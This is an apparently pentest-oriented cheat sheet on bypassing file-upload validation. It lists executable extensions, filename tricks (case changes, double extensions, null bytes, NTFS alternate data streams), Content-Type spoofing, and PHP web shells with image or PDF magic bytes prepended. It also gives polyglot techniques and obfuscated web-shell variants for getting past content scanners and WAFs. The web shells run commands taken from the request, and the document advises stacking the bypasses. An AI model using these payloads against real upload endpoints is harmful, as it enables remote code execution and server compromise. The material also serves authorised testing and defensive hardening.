# Bypassing validation: extension, Content-Type, magic bytes, content scanners

Distilled from notes 01, 02, 04, 05, 08, 13. Paraphrased. Match the bypass to the checked property.

## Which layer? (probe first)
Random-extension accepted = BLACKLIST. Rejected = ALLOWLIST. Does spoofing only the Content-Type header pass? = content-type check. Need valid magic bytes? = signature check. Content scanned for `<?php`? = content scanner.

## Executable extensions to try (when blacklist)
- PHP: `.php .php3 .php4 .php5 .php7 .pht .phps .phar .phpt .phtml .phtm .pgif .inc` and `.shtml` (SSI).
- ASP/.NET: `.asp .aspx .cer .asa .ashx`.
- JSP: `.jsp .jspx .jsw .jsv .jspf`.
- Perl/CGI `.pl .cgi`, ColdFusion `.cfm`.

## Extension blacklist bypasses
- Case: `shell.pHp`, `shell.PHP` (validator case-sensitive, MIME map not).
- Double extension: `shell.php.jpg` (parse-dependent, some execute the first exec extension).
- Reverse double extension: `shell.jpg.php` / `shell.php.jpg` - Apache `AddHandler` executes ANY name containing `.php`.
- Trailing chars (Windows strips on save): `shell.php.`, `shell.asp ` (space - Starbucks note 11), `shell.php...`.
- Null byte / semicolon (high-level validator vs low-level C filename handling): `shell.php%00.jpg`, `shell.asp;.jpg`.
- URL-encode / double-encode dots/slashes: `exploit%2Ephp` (validated encoded, decoded server-side).
- Multibyte unicode -> null/dot after normalization: `xC0 x2E`, `xC4 xAE`, `xC0 xAE` -> `x2E`.
- NTFS alternate data stream: `shell.php::$DATA`.
- Non-recursive strip: if the server strips `.php` once, `exploit.p.phphp` -> leaves `.php`.

## Extension allowlist bypasses
Loose regex (`\.jpg` matched anywhere) lets `shell.php.jpg` / `shell.jpg.php` through. Exploit a parse discrepancy between the validator and the server's filename handling. Otherwise pivot to content-type or magic-byte angles with an allowed extension.

## Content-Type / MIME bypass (it's CLIENT-controlled)
In the multipart part:
- Keep malicious extension, set an allowed MIME: `filename="shell.php"` + `Content-Type: image/png`.
- Keep an allowed extension, set a PHP MIME where needed: `filename="shell.png"` + `Content-Type: application/x-php`.
PHP content-types to try: `application/x-httpd-php`, `application/x-php`, `text/x-php`, `application/x-httpd-php-source`.

## Magic-byte / file-signature bypass (prepend the signature)
```
GIF89a<?php system($_GET["cmd"]); ?>                         # GIF
\x89PNG\x0D\x0A\x1A\x0A<?php system($_GET["cmd"]); ?>        # PNG
\xFF\xD8\xFF\xE0<?php system($_GET["cmd"]); ?>              # JPEG
%PDF-1.5<?php system($_GET["cmd"]); ?>                       # PDF
\x50\x4B\x03\x04<?php system($_GET["cmd"]); ?>              # ZIP
```
The file is detected as the image type at validation but executes as PHP if served with a .php extension / in a PHP-exec context.

## Polyglot (valid image AND executes)
ExifTool to embed PHP in JPEG EXIF metadata (PortSwigger polyglot lab). Or `GIF89a<?php system($_GET["cmd"]); __halt_compiler();?>` / `cat stub.php archive.zip > polyglot.php`. A polyglot defeats a magic-byte check but is stripped by a parser that RE-ENCODES the image.

## Content-scanner bypass (obfuscated PHP) - note 05, 13
```
<?=`$_GET[0]`?>                                   # short tag + backticks
<?php $f='sy'.'stem';$f($_GET['cmd']); ?>         # concat
<?php $a="\x73\x79\x73\x74\x65\x6d";$a($_GET['cmd']); ?>  # hex
<?php eval(base64_decode('...')); ?>              # base64
<?php assert($_GET['cmd']); ?>                    # assert (PHP<7.2)
```
WAF function rotation (note 13): if `system` is blocked, try `exec`/`passthru`/`shell_exec`/`popen`/backticks/`proc_open` (cross-ref os-command-injection).

## Combine
Against layered filters, stack bypasses: allowed extension + spoofed Content-Type + prepended magic bytes + obfuscated payload.
